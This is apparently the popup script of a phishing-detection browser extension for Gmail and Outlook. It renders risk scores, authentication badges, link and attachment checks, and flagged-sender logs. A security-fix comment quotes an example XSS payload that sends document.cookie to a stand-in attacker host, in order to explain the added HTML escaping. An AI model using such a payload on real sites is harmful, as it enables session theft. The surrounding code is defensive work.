const OUTCOME_COLORS = {
  SAFE_INBOX: "#1e7d4b",
  WARNING_BANNER: "#c9962c",
  QUARANTINE: "#c0392b"
};
const OUTCOME_LABELS = {
  SAFE_INBOX: "Safe Inbox",
  WARNING_BANNER: "Inbox + Warning",
  QUARANTINE: "Quarantine"
};
const CATEGORY_LABELS = { sender: "Sender", content: "Content", links: "Links", attachments: "Attachments", platform: "Platform" };
const CATEGORY_ICONS = { sender: "🪪", content: "📝", links: "🔗", attachments: "📎", platform: "🏳️" };

// BUG FIX (round-7, security): every place below that builds HTML via a
// template string and inserts it with .innerHTML now escapes user/attacker
// -controlled text first. This popup previously inserted the raw email
// subject, link anchor text, and sender address straight into innerHTML.
// All three are attacker-controlled — an email's Subject header or a
// link's visible text is read via .textContent (which decodes entities),
// stored as-is, and was later re-inserted as literal HTML. A subject like
// `Hi <img src=x onerror=fetch('https://evil.com/x?c='+document.cookie)>`
// would execute inside this popup's page — which has chrome.storage and
// chrome.tabs access — the moment the popup opened. escapeHtml() below
// neutralizes the five characters that matter for breaking out of text
// content in HTML.
function escapeHtml(str) {
  return String(str == null ? "" : str).replace(/[&<>"']/g, ch => (
    { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[ch]
  ));
}

const contentEl = document.getElementById("content");
const scanBtn = document.getElementById("scanBtn");
const consentPanel = document.getElementById("consentPanel");
const consentEmailEl = document.getElementById("consentEmail");
const historySection = document.getElementById("historySection");
const historyList = document.getElementById("historyList");
const autoScanCheckbox = document.getElementById("autoScanCheckbox");
const autoScanListCheckbox = document.getElementById("autoScanListCheckbox");
const zoneList = document.getElementById("zoneList");
const zoneEmpty = document.getElementById("zoneEmpty");
const dangerCountEl = document.getElementById("dangerCount");
const moderateCountEl = document.getElementById("moderateCount");

let activeTabId = null;
let currentEmail = null;
let currentZone = "danger";

// ---------- Tab navigation ----------

document.querySelectorAll(".pd-tab").forEach(tabBtn => {
  tabBtn.addEventListener("click", () => {
    document.querySelectorAll(".pd-tab").forEach(b => b.classList.remove("pd-tab-active"));
    document.querySelectorAll(".pd-tab-panel").forEach(p => p.classList.remove("pd-tab-panel-active"));
    tabBtn.classList.add("pd-tab-active");
    document.getElementById(`tab-${tabBtn.dataset.tab}`).classList.add("pd-tab-panel-active");
    if (tabBtn.dataset.tab === "zones") renderZoneList();
  });
});

document.querySelectorAll(".pd-zone-btn").forEach(btn => {
  btn.addEventListener("click", () => {
    document.querySelectorAll(".pd-zone-btn").forEach(b => b.classList.remove("pd-zone-btn-active"));
    btn.classList.add("pd-zone-btn-active");
    currentZone = btn.dataset.zone;
    renderZoneList();
  });
});

// ---------- Gauge (speedometer) ----------

function buildGaugeSVG(score) {
  const angle = 180 - (score / 100) * 180;
  const rad = (angle * Math.PI) / 180;
  const cx = 90, cy = 90, r = 72;
  const needleX = cx + r * Math.cos(rad);
  const needleY = cy - r * Math.sin(rad);

  const arc = (startAngle, endAngle, color) => {
    const toXY = (deg) => {
      const a = (deg * Math.PI) / 180;
      return [cx + r * Math.cos(a), cy - r * Math.sin(a)];
    };
    const [x1, y1] = toXY(startAngle);
    const [x2, y2] = toXY(endAngle);
    const largeArc = Math.abs(startAngle - endAngle) > 180 ? 1 : 0;
    return `<path d="M ${x1} ${y1} A ${r} ${r} 0 ${largeArc} 0 ${x2} ${y2}" stroke="${color}" stroke-width="16" fill="none" stroke-linecap="round"/>`;
  };

  return `
    <svg viewBox="0 0 180 100" width="180" height="100">
      ${arc(180, 108, "#c0392b")}
      ${arc(108, 72, "#c9962c")}
      ${arc(72, 0, "#1e7d4b")}
      <line x1="${cx}" y1="${cy}" x2="${needleX}" y2="${needleY}" stroke="#182a4e" stroke-width="4" stroke-linecap="round"/>
      <circle cx="${cx}" cy="${cy}" r="6" fill="#182a4e"/>
    </svg>
  `;
}

// ---------- Home tab rendering ----------

function renderSummaryRows(summary) {
  if (!summary) return "";
  return Object.entries(summary)
    .filter(([, items]) => items && items.length > 0)
    .map(([key, items]) => `
      <div class="pd-summary-row">
        <span class="pd-summary-label">${CATEGORY_ICONS[key] || ""} ${CATEGORY_LABELS[key] || key}</span>
        <ul class="pd-summary-items">${items.map(i => `<li>${escapeHtml(i.label)}</li>`).join("")}</ul>
      </div>
    `).join("");
}

function renderStats(stats) {
  if (!stats) return "";
  const ageText = typeof stats.senderDomainAgeDays === "number"
    ? stats.senderDomainAgeDays + " days"
    : "Unknown";
  const seenText = typeof stats.senderFirstSeenDays === "number"
    ? (stats.senderFirstSeenDays === 0 ? "First time seen by A.E.G.I.S." : `${stats.senderFirstSeenDays} day(s)`)
    : "Unknown";
  return `
    <div class="pd-summary-row">
      <span class="pd-summary-label">📊 Stats</span>
      <ul class="pd-summary-items">
        <li>Links scanned: ${stats.linksScanned} · flagged: ${stats.linksFlagged}</li>
        <li>Attachments scanned: ${stats.attachmentsScanned} · flagged: ${stats.attachmentsFlagged}</li>
        <li>Sender domain age: ${ageText}</li>
        <li>Known to A.E.G.I.S. for: ${seenText}</li>
        <li>Risk phrases matched: ${stats.contentPhraseCount}</li>
        <li>Severity: ${stats.severity}</li>
      </ul>
    </div>
  `;
}

// ---------- Authentication badges (SPF / DKIM / DMARC) ----------

const AUTH_BADGE_META = {
  pass: { cls: "pd-auth-pass", label: "Pass" },
  fail: { cls: "pd-auth-fail", label: "Not published" },
  none: { cls: "pd-auth-warn", label: "Monitor only" },
  quarantine: { cls: "pd-auth-pass", label: "Quarantine policy" },
  reject: { cls: "pd-auth-pass", label: "Reject policy" },
  published: { cls: "pd-auth-pass", label: "Published" },
  unknown: { cls: "pd-auth-unknown", label: "Unknown" },
  unavailable: { cls: "pd-auth-unknown", label: "Not available" }
};

function authBadge(name, status) {
  const meta = AUTH_BADGE_META[status] || AUTH_BADGE_META.unknown;
  return `<div class="pd-auth-chip ${meta.cls}"><span class="pd-auth-name">${name}</span><span class="pd-auth-status">${meta.label}</span></div>`;
}

function renderAuthSection(stats) {
  if (!stats) return "";
  return `
    <div class="pd-dashboard-section">
      <h2>🔐 Authentication (SPF / DKIM / DMARC)</h2>
      <div class="pd-auth-row">
        ${authBadge("SPF", stats.spfStatus)}
        ${authBadge("DKIM", stats.dkimStatus)}
        ${authBadge("DMARC", stats.dmarcStatus)}
      </div>
      <p class="muted small pd-auth-note">DKIM can't be verified from a webmail tab — it requires the raw message headers, which Gmail/Outlook don't expose to extensions. SPF and DMARC are checked live against the sending domain's public DNS.</p>
    </div>
  `;
}

// ---------- Attachment analysis ----------

function renderAttachmentsSection(result) {
  const atts = result.attachments;
  if (!atts || atts.length === 0) return "";
  return `
    <div class="pd-dashboard-section">
      <h2>📎 Attachments (${atts.length})</h2>
      <ul class="breakdown">
        ${atts.slice(0, 10).map(a => `<li>${escapeHtml(a.name || "")}</li>`).join("")}
      </ul>
    </div>
  `;
}

function renderResult(result) {
  const color = OUTCOME_COLORS[result.outcome] || "#8a93a3";
  const label = OUTCOME_LABELS[result.outcome] || result.outcome;
  const v = result.verdict || {};
  const stats = result.stats || {};

  const linksHtml = (result.links && result.links.length)
    ? `<div class="pd-dashboard-section pd-links-section">
        <h2>🔗 Link reputation &amp; destination check (${result.links.length})</h2>
        <ul class="breakdown">
          ${result.links.slice(0, 8).map(l => {
            let host = l.href || l;
            try { host = new URL(l.href || l).hostname; } catch (e) {}
            const textPart = l.text ? ` — anchor text: "${escapeHtml(l.text.slice(0, 30))}"` : "";
            return `<li><span class="pd-link-host">${escapeHtml(host)}</span>${textPart}</li>`;
          }).join("")}
        </ul>
      </div>`
    : "";

  contentEl.innerHTML = `
    <div class="sender">${escapeHtml(result.email)}</div>
    <div class="pd-gauge-wrap">
      ${buildGaugeSVG(result.score)}
      <div class="pd-gauge-score" style="color:${color}">${result.score}</div>
      <div class="pd-gauge-label" style="color:${color}">${label}</div>
    </div>
    <div class="pd-verdict-box" style="border-color:${color}">
      <span class="pd-verdict-icon">${v.icon || ""}</span>
      <span><strong>${v.title || ""}</strong> — ${v.message || ""}</span>
    </div>
    ${renderAuthSection(stats)}
    <div class="pd-dashboard-section">
      <h2>🕵️ Risk factor breakdown</h2>
      <div class="pd-summary-rows">${renderSummaryRows(result.summary)}${renderStats(stats)}</div>
    </div>
    ${linksHtml}
    ${renderAttachmentsSection(result)}
  `;
  scanBtn.textContent = "Rescan this email";
}

function renderEmpty(msg) {
  contentEl.innerHTML = `<p class="muted">${msg}</p>`;
}

async function renderHistory(email) {
  const { dangerZoneLog = [] } = await chrome.storage.local.get("dangerZoneLog");
  const past = dangerZoneLog.filter(h => h.email.toLowerCase() === email.toLowerCase());
  if (past.length === 0) {
    historySection.classList.add("pd-hidden");
    return;
  }
  historySection.classList.remove("pd-hidden");
  historyList.innerHTML = past
    .slice(0, 10)
    .map(h => `<li>Flagged at score ${h.score}/100<span class="pd-history-date">${new Date(h.ts).toLocaleString()}</span></li>`)
    .join("");
}

// Issue #6 fix: look up the per-email result map instead of a single
// global "last write wins" key, and render directly, called both on
// popup init and whenever storage changes while the popup stays open.
async function loadAndRenderCurrentEmail() {
  if (!currentEmail) return;
  const { scanResultsByEmail = {} } = await chrome.storage.local.get("scanResultsByEmail");
  const result = scanResultsByEmail[currentEmail.toLowerCase()];
  if (result) {
    renderResult(result);
    renderHistory(currentEmail);
    renderZoneList();
  }
}

// ---------- Zones tab rendering ----------

async function renderZoneList() {
  const { dangerZoneLog = [], moderateZoneLog = [] } = await chrome.storage.local.get(["dangerZoneLog", "moderateZoneLog"]);
  dangerCountEl.textContent = dangerZoneLog.length;
  moderateCountEl.textContent = moderateZoneLog.length;

  const items = currentZone === "danger" ? dangerZoneLog : moderateZoneLog;
  if (items.length === 0) {
    zoneList.innerHTML = "";
    zoneEmpty.classList.remove("pd-hidden");
    return;
  }
  zoneEmpty.classList.add("pd-hidden");
  zoneList.innerHTML = items.map(item => `
    <li class="pd-zone-item ${currentZone === "moderate" ? "pd-zone-item-moderate" : ""}">
      <div class="pd-zone-item-email">${escapeHtml(item.email)}</div>
      <div class="pd-zone-item-subject">${escapeHtml(item.subject) || "(no subject captured)"}</div>
      <div class="pd-zone-item-meta">
        <span>Score: ${item.score}/100</span>
        <span>${new Date(item.ts).toLocaleString()}</span>
      </div>
    </li>
  `).join("");
}

// ---------- Live updates while popup is open ----------
// Fixes the "stuck on Scanning…" issue: previously the popup checked
// storage exactly once at open time. If the scan hadn't finished yet (or
// belonged to a different message in a thread), it never updated again.
chrome.storage.onChanged.addListener((changes, area) => {
  if (area !== "local") return;
  if (changes.scanResultsByEmail) loadAndRenderCurrentEmail();
  if (changes.dangerZoneLog || changes.moderateZoneLog) renderZoneList();
});

// ---------- Init ----------

async function init() {
  // BUG FIX (round-13): the About tab's version string was a hand-typed
  // literal in popup.html ("Version 0.12.0") that nobody remembered to bump
  // alongside manifest.json's real version — the two drifted apart (About
  // tab: 0.12.0 vs. the manifest / chrome://extensions "unpacked" version,
  // which was already several releases ahead). chrome.runtime.getManifest()
  // reads the actual installed manifest at runtime, so this can now never
  // go stale again — there is exactly one source of truth (manifest.json's
  // "version" field) and every surface that shows a version reads from it.
  const versionEl = document.getElementById("aboutVersion");
  if (versionEl) versionEl.textContent = chrome.runtime.getManifest().version;

  // Issue #10: auto-scan (including URL scanning) now defaults ON, matching
  // content.js, so the open message scans itself without a click.
  const { autoScanEnabled = true, autoScanListEnabled = true } =
    await chrome.storage.local.get(["autoScanEnabled", "autoScanListEnabled"]);
  autoScanCheckbox.checked = autoScanEnabled;
  autoScanListCheckbox.checked = autoScanListEnabled;

  const [tab] = await chrome.tabs.query({ active: true, currentWindow: true });
  if (!tab) return renderEmpty("Open Gmail or Outlook Web to get started.");
  activeTabId = tab.id;

  chrome.tabs.sendMessage(tab.id, { type: "GET_OPEN_EMAILS" }, async (response) => {
    if (chrome.runtime.lastError || !response || !response.emails || response.emails.length === 0) {
      renderEmpty("Open an email in Gmail or Outlook to see its trust score here.");
      return;
    }
    currentEmail = response.emails[0];

    const { scanResultsByEmail = {} } = await chrome.storage.local.get("scanResultsByEmail");
    const existing = scanResultsByEmail[currentEmail.toLowerCase()];
    if (existing) {
      renderResult(existing);
    } else if (autoScanEnabled) {
      renderEmpty("Scanning…");
    } else {
      renderEmpty("Not yet scanned. Click the header inside the email, or use the Scan tab below, to check it.");
    }
    renderHistory(currentEmail);
  });

  renderZoneList();
}

// ---------- Scan + consent flow ----------

scanBtn.addEventListener("click", () => {
  if (!currentEmail) return;
  consentEmailEl.textContent = currentEmail;
  consentPanel.classList.remove("pd-hidden");
});

document.getElementById("consentDeny").addEventListener("click", () => {
  consentPanel.classList.add("pd-hidden");
});

document.getElementById("consentAllow").addEventListener("click", () => {
  consentPanel.classList.add("pd-hidden");
  renderEmpty("Scanning…");
  chrome.tabs.sendMessage(activeTabId, { type: "MANUAL_SCAN", email: currentEmail }, async () => {
    await loadAndRenderCurrentEmail();
  });
});

// ---------- Settings ----------

autoScanCheckbox.addEventListener("change", () => {
  chrome.storage.local.set({ autoScanEnabled: autoScanCheckbox.checked });
});

autoScanListCheckbox.addEventListener("change", () => {
  chrome.storage.local.set({ autoScanListEnabled: autoScanListCheckbox.checked });
});

const clearCacheBtn = document.getElementById("clearCacheBtn");
if (clearCacheBtn) {
  clearCacheBtn.addEventListener("click", async () => {
    // Clears only the per-sender score cache (scanResultsByEmail/lastScan) —
    // deliberately NOT contactWhitelist, so trusted contacts stay trusted.
    // Useful after a fix that changes how a sender is identified: an old,
    // wrongly-keyed cache entry from before the fix can otherwise keep
    // showing a stale score for that sender indefinitely, since this cache
    // has no TTL (it's pruned by count, not by age).
    await chrome.storage.local.remove(["scanResultsByEmail", "lastScan"]);
    clearCacheBtn.textContent = "Cleared";
    clearCacheBtn.disabled = true;
    setTimeout(() => {
      clearCacheBtn.textContent = "Clear scan cache";
      clearCacheBtn.disabled = false;
    }, 1500);
    if (currentEmail) await loadAndRenderCurrentEmail();
  });
}

init();
